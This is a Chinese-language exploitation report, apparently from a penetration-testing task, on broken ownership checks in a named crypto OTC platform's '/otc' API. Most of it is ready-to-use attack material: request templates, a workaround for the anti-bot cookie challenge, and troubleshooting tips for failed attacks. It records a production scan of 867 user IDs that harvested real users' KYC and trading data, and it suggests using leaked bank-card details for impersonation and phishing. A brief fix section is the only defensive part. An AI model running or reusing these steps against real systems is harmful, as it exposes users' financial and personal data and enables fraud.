# AEGET /otc 订单面水平越权（读订单 / 读收款账户 / 读用户统计 / 写订单聊天）

## 0. 结论

`/otc` 命名空间下的鉴权只有"是否携带有效 JWT"，没有"该资源是否属于我"。
四个接口可跨用户读写，任意一个普通注册用户即可利用。

| # | 接口 | 方法 | 越权类型 | 泄露/影响 |
|---|------|------|----------|-----------|
| 1 | `/otc/order/info?id=<orderId>` | GET | 水平越权读 | 订单全量：takerId、对手方真名、金额、方向、状态 |
| 2 | `/otc/order/getReceipt?id=<orderId>` | GET | 水平越权读 | 该订单**全部收款账户明文**：持卡人姓名、银行卡号、开户行、钱包地址、凭证图 URL |
| 3 | `/otc/user/statistic?userId=<otcUserId>` | GET | 水平越权读 | 他人实名/手机/邮箱认证状态、完成单数、累计交易额、注册时间、30 天单量；**不校验租户** |
| 4 | `/otc/order/reply/createTxt` | POST | 水平越权写 | 向任意订单聊天注入任意文本消息 |

## 1. 前置条件

1. **任意一个有效会话 JWT**（自建账号即可；本产品的注册/登录绕过链见知识库
   `aeget-uc-p-register-verifycode-geetest-bypass`、`aeget-uc-p-reset-second-no-phonecode-any-account-takeover`）。
2. **一个他人订单号或 OTC 用户 id**。订单号是 19 位雪花字符串（如 `586412490276019648`），
   可从自己的订单列表里对手方信息、分享链接、客服工单、截图等处获得；OTC 用户 id 是整数（如 `8040474`、`80326459`）。
3. 公共请求头（缺 `tenantId` 会路由到错误租户）：

```
Authorization: <JWT>
platform: web
version: 1.0.0
lang: en
tenantId: 3            # dev 部署为 3；生产 aeget.com 普通用户为 0
asi-uuid: <任意 uuid>
```

4. **生产 aeget.com 额外前置：边缘反爬 `fl_js_validator_269`**。
   未带 Cookie 时返回 278B HTML，其中脚本向 `document.cookie` 写入该值；
   把它解析出来回填到 Cookie 头才放行，挑战会周期重发（867 请求期间需重解 19 次）。
   只带这个 Cookie 不带 `Authorization` → 403/0B，两件套缺一不可。

## 2. 复现步骤（双账号对照，缺一不可）

### 2.1 先证明 B 的身份、再证明 B 没有订单

```http
GET /uc/u/user/infos HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
platform: web
version: 1.0.0
tenantId: 3
```
期望：`{"code":0,"data":{"id":"3000275","tel":"<B手机号>"}}` —— 确认 token 属于 B。

```http
GET /otc/order/list HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
```
期望：`{"code":0,"data":{"data":[],"total":0}}` —— B 名下 0 单。
**这一步是排除误报的关键**：后面读到的订单不可能"本来就是 B 自己的"。

### 2.2 跨用户读订单详情

```http
GET /otc/order/info?id=<A_ORDER_ID> HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
platform: web
version: 1.0.0
tenantId: 3
```
成立判据：`code=0`，`data.takerId` 指向 A 的 OTC id，且 `data.otherSideRealName`、`direction`、`status`、金额字段齐全。
示例回显结构（值已脱敏）：

```json
{"code":0,"data":{"id":"<A_ORDER_ID>","takerId":<A_OTC_UID>,"otherSideRealName":"<REDACTED>","direction":"S","status":4,...}}
```

### 2.3 跨用户读收款账户（最值钱的一发）

```http
GET /otc/order/getReceipt?id=<A_ORDER_ID> HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
tenantId: 3
```
成立判据：返回数组，每项含 `name`（持卡人）、`account`（卡号/钱包地址）、`depositBank`、`type`、`receiptImage`。
示例结构：

```json
{"code":0,"data":[
  {"id":1115,"name":"<REDACTED>","account":"<REDACTED_CARD>","depositBank":"<REDACTED_BANK>","type":2,"receiptImage":"https://<bucket>.s3.<region>.amazonaws.com/otc/<file>"},
  {"id":1127,"account":"<REDACTED_CARD>"}
]}
```
注意 `receiptImage` 直接是对象存储的公网 URL，匿名可下载。

### 2.4 按 userId 读他人账号状态与交易统计

```http
GET /otc/user/statistic?userId=<A_OTC_UID> HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
tenantId: 3
```
成立判据：返回 `authentication` / `phoneAuthentication` / `emailAuthentication`、`completedOrders`、`allOrders`、`completionRate`、`completedOrders30Days`、`buyCount`、`totalTransactionAmount`、`registerTime`、`createDay`。

```json
{"code":0,"data":{"emailAuthentication":true,"phoneAuthentication":true,"authentication":true,"completedOrders":94,"allOrders":183,"completionRate":"0.9400","registerTime":"2025-09-10T07:54:53.000+00:00","createDay":417,"firstTransactionDay":349,"totalTransactionAmount":17268.6539}}
```
该接口可低速率遍历 userId，用于筛选"已实名 + 有成交 + 交易额大"的目标再回头挖订单号。

### 2.5 跨用户写：向他人订单聊天注入消息

```http
POST /otc/order/reply/createTxt HTTP/1.1
Host: <target>
Authorization: <B_TOKEN>
Content-Type: application/x-www-form-urlencoded
tenantId: 3

id=<A_ORDER_ID>&content=<唯一探针串>
```
期望回显：

```json
{"code":0,"msg":"success","data":{"id":<msgId>,"orderId":"<A_ORDER_ID>","source":0,"note":"<唯一探针串>"}}
```
闭环判据：用 **A 的 token** 请求 `GET /otc/order/reply/list?id=<A_ORDER_ID>`，能读到刚注入的探针串 → 跨用户写成立。

## 3. 阴性对照（必做）

| 对照 | 预期 | 说明 |
|------|------|------|
| `GET /otc/order/info?id=999999999999999999` | `No matching record` | 排除"参数被忽略、永远回落到自己的单" |
| `GET /otc/user/statistic?userId=999999999` | `data:null` | 同上 |
| `GET /otc/user/statistic?userId=<本人 uc id>` | `data:null` | 证明 id 空间是 OTC userId，不是 UC 账号 id（最佳正对照） |
| B 的 token 读 `GET /otc/order/reply/list?id=<A_ORDER_ID>` | `{"code":-1,"msg":"7031"}` | 说明 **list 有归属校验、createTxt 没有** —— 同命名空间内鉴权不一致，正是本洞的入口线索 |
| B 的 token 向不存在的订单号调 `reply/createTxt` | `{"code":-1,"msg":"invalid_id"}` | 证明 id 参数真被解析，不是静默忽略后随便落库 |
| 生产 `statistic` 去掉 `Authorization`（保留已解反爬 Cookie） | `HTTP 403 / 0B` | 攻击面是"任意注册用户"，不是匿名 |

## 4. 常见失败原因

- **401 / 未登录**：JWT 过期或没带 `Authorization`。
- **403 / 0B 但 token 很新**：撞在生产边缘反爬 `fl_js_validator_269` 上，先解挑战 Cookie 再打。
- **租户错 / code 非 0**：`tenantId` 与账号所属租户不一致；dev 部署为 3，生产普通用户 0。
- **order/info 空但 order/list 有数据**：订单号必须是 19 位字符串，按整数处理会截断精度（JS/Python 都要按 str 传）。
- **createTxt 返回成功但对方看不到**：订单已关闭/direction 不匹配；换一个进行中（status 为进行态）的订单再试。
- **statistic 命中率 0**：id 段不在该租户的 OTC id 段，先用 `/otc/advertising/list` 取真实种子再向两侧扩。
- **全站 404**：Host 打到了前端 SPA，没命中 OTC 后端；换实际承载 `/otc` 的入口域（同族部署常有多个前端域指向同一后端）。

## 5. 影响与可延伸玩法

- **PII 直出**：持卡人真实姓名 + 完整银行卡号 + 开户行 + 钱包地址 = 冒充放币方、伪造"已付款请放币"、社工退款、精准钓鱼的完整素材。
- **聊天注入**：在对手方的订单聊天窗口里说话，天然具备"官方/对手方"语境。
- **用户画像批量导出**：`statistic` 无速率限制、无 403，线性放大后即"KYC 状态 + 注册时间 + 单量 + 累计成交额"表。
- **链式扩散**：任一泄露订单号 → takerId → statistic 拉对手方画像 → 再挖对方其他订单号。
- **上传+桶匿名可读放大**：`POST /otc/commons/upload` 零内容校验（`.html` 变体可过，返回 S3 URL），且 `/img/otc/` 桶前缀匿名可读。

## 6. 修复建议（给甲方）

在 service 层对四个接口统一加资源归属校验：`order.takerId == token.userId || order.makerId == token.userId`；
`statistic` 只允许 `userId == token.userId`（或按角色放行）且校验 tenantId 一致；
`reply/createTxt` 必须校验 orderMember 关系后再落库；`getReceipt` 返回前对卡号做掩码（前 6 后 4）。

## 7. 二次独立复核记录（2026-11-01 20:03，新开两个账号）

| 步骤 | 报文 | 回显 |
|------|------|------|
| 受害者侧读线程 | `GET /otc/order/reply/list?id=586412490276019648`，带受害方 JWT | `200 {"code":0,"data":[{"id":2264,"note":"vfy27-1793559568"},{"id":2263,"note":"i377-probe"},...]}` |
| 攻击者侧写线程 | `POST /otc/order/reply/createTxt`，body `id=586412490276019648&content=i377-probe`，非归属账号 JWT | `200 {"code":0,"data":{"id":2263,"note":"i377-probe"}}` |
| 攻击者侧读线程（对照） | `GET /otc/order/reply/list?id=586412490276019648`，另一非归属账号 JWT | `200 {"code":-1,"msg":"7031","data":null}` |
| 攻击者侧读订单 | `GET /otc/order/info?id=586412490276019648`，任意账号 JWT | `200 1381B {"code":0,"data":{"id":"586412490276019648","takerId":8040474,...}}` |

## 8. 生产 aeget.com 跨租户复核（2026-11-01，单接口复测 + 批量枚举配方）

### 8.1 前置

- 一枚生产环境普通注册用户 JWT（`Authorization: <REDACTED>`，账号 `tenantId=0`）；
- 公共头 `platform: web`、`tenantId: 0`；
- 已解 `fl_js_validator_269` Cookie；
- 串行 ≥1.5s/请求（本轮压测另用 0.15s 间隔 2 线程，未触发限流）。

### 8.2 种子：从在架广告直接拿真实 userId

```http
GET /otc/advertising/list?direction=S&pageSize=100 HTTP/1.1
Host: aeget.com
Authorization: <REDACTED>
platform: web
tenantId: 0
```

回显 `200 / 4812B`：

```json
{"code":0,"data":{"total":6,"data":[{"merchantId":116,"userId":80326476,"realName":"<REDACTED>","remark":"<REDACTED 联系电话>"}]}}
```

→ 一次拿到 5–6 个真实商户 userId，同时顺带泄露商户真名与联系电话（`remark` 字段）。

### 8.3 单发验证（跨用户 + 跨租户）

```http
GET /otc/user/statistic?userId=80326459 HTTP/1.1
Host: aeget.com
Authorization: <REDACTED>
platform: web
tenantId: 0
```

回显 `200 / 405B`：

```json
{"code":0,"msg":"success","data":{"emailAuthentication":true,"phoneAuthentication":true,"authentication":true,"completedOrders":513,"allOrders":846,"completionRate":"0.9378","completedOrders30Days":15,"registerTime":"<REDACTED>","totalTransactionAmount":"<REDACTED>"}}
```

受害商户所在 `tenantId=4`，攻击者 token `tenantId=0` → **跨租户成立**。

### 8.4 越过「商户主页展示」的设计边界

前端 `fetchOtcStatistic(userId)` 原用于商户主页展示，但字段集含 KYC/认证状态、注册时间与累计成交额。
实测 `userId=80326455` 不在任何在架广告中（非商户普通交易用户），同样 `200 / 446B` 返回 `completedOrders=94, allOrders=183, completionRate=0.9400` 与 KYC 布尔
→ 影响面不止商户，覆盖全站注册用户。

### 8.5 阴性对照

| 对照 | 回显 | 结论 |
|------|------|------|
| `userId=999999999` | `200 / 38B {"code":0,"data":null}` | 排除空写兜底 |
| `userId=<本人 uc id>`（如 60032848） | `38B data:null` | id 空间是 OTC userId，不是 UC 账号 id |
| 同 URL 去掉 `Authorization` | `HTTP 403 / 0B` | 攻击面是"任意注册用户"，不是匿名 |

### 8.6 批量导出能力（量化）

- `userId=80326450..80326540` 连续 91 次 → 命中 8 个互不相同的真实用户：80326455 / 80326459 / 80326468 / 80326476 / 80326481 / 80326530 / 80326531 / 80326537；
- `userId=80347440..80347460` → 命中 1 个：80347450（388 单）；
- 合计 **112 请求 → 9 个互不相同的真实账号，命中率约 8%**，串行 1.5s 间隔未触发风控。

### 8.7 生产复测失败时的常见原因

- `code` 非 0 / `data` 为空：`tenantId` 头与账号租户不一致，生产普通用户常见 `0`；
- `403 / 0B`：JWT 过期、漏带 `Authorization`，或未过 `fl_js_validator_269` 反爬；
- 命中率 0：id 区间不在该租户的 OTC id 段，先用 `/otc/advertising/list` 取种子再向两侧扩 ±100；
- 429 / 风控：并发过高，降到串行 ≥1.5s。

## 9. 生产规模验证 + 同族端点矩阵（2026-11-01 23:16–23:25 UTC）

环境：本任务执行机（Linux，Python 3.13 + requests），目标 `https://aeget.com`，JWT 为生产普通用户
（`Authorization: <REDACTED>`，`tenantId=0`），全部请求带 `platform: web`、`tenantId: 0`
与自动重解的 `fl_js_validator_269` Cookie。

### 9.1 反爬前置的可操作性

- 无 Cookie 请求回 **278B HTML**，脚本把挑战值写入 `document.cookie`；
- 解析该值回填 Cookie 后同请求放行；挑战周期性重发，867 次请求期间共重解 **19 次**；
- 只带 Cookie 不带 `Authorization` → **403 / 0B**（反爬不是鉴权，鉴权仍是 JWT）。

### 9.2 单发回显（200 / 446B）

```http
GET /otc/user/statistic?userId=80326455 HTTP/1.1
Host: aeget.com
Authorization: <REDACTED>
platform: web
tenantId: 0
Cookie: fl_js_validator_269=<已解值>
```

```json
{"code":0,"msg":"success","data":{"emailAuthentication":true,"phoneAuthentication":true,"authentication":true,"completedOrders":94,"allOrders":183,"completionRate":"0.9400","registerTime":"2025-09-10T07:54:53.000+00:00","createDay":417,"firstTransactionDay":349,"totalTransactionAmount":17268.6539}}
```

请求里没有任何"我是谁"的声明，服务端也没回任何归属校验错误 → 直接返回他人画像。

### 9.3 867 请求规模验证

| 项 | 值 |
|----|----|
| id 区间 | 80326445 – 80327315（连续 867 个） |
| 并发/间隔 | 2 线程，0.15s → 约 4.4 req/s |
| 请求数 / 命中数 | 867 / **27 个互不相同的 userId**（约 3.1%） |
| 403 / 异常 | 0 / 0 |
| 反爬重解 | 19 次 |
| 高价值样本 | 80326459：513/846 单、累计 **186715.7599 USDT**；80327315：88/114 单、13350.6439 USDT |

与 8.6 的单段数据对照：80326450–80326540 段 8.8%（8/91），本次混合段 3.1%（27/867），同量级
→ 说明命中率只由 id 段密度决定，接口本身无任何累计/频率门槛，可线性放大。

### 9.4 同族端点矩阵（同一 JWT，同一 victim userId=80326459）

| 端点 | 回显 | 判定 |
|------|------|------|
| `/otc/user/statistic?userId=80326459` | `200 / 446B`，他人 KYC+交易统计 | **唯一越权点** |
| `/otc/user/info?userId=80326459` | `200 / 506B`，与 `userId=80347450` 回包**逐字节相同** | 参数被忽略，返回本账号资料，不是越权 |
| `/otc/advertising/list?userId=80326459` | `200 / 4812B`，与不带参数完全相同 | 参数被忽略 |
| `/otc/merchant/merchantPage?userId=80326459` | `{"code":-1,"msg":"invalid_merchantId"}` | 只认 `merchantId`，传 userId 无效 |

→ 排查同类目标时：**只有 `statistic` 会随 userId 变化**。`info` / `advertising/list` 返回数据不代表命中
（它们永远返回你自己的数据），这是最容易误报的两条。

### 9.5 对照汇总

- 正对照：`userId=60032848`（本人 uc id）→ `200 / 38B data:null`，证明 id 空间是 OTC userId；
- 阴性：`userId=999999999` → `data:null`；无 `Authorization`（含已解 Cookie）→ `403 / 0B`；
- 分支对照：三个兄弟端点均不复现，越权面定位在 `/otc/user/statistic` 单点。

### 9.6 产物

`/opt/artex/data/tasks/1/prod_stat_scale/{hits_snapshot.jsonl,scan.log,scan.py,sibling_matrix.json,sibling_matrix2.json}`
（`scan.py` 内含反爬自动重解 + 命中落 jsonl 的完整实现，可直接改用。）
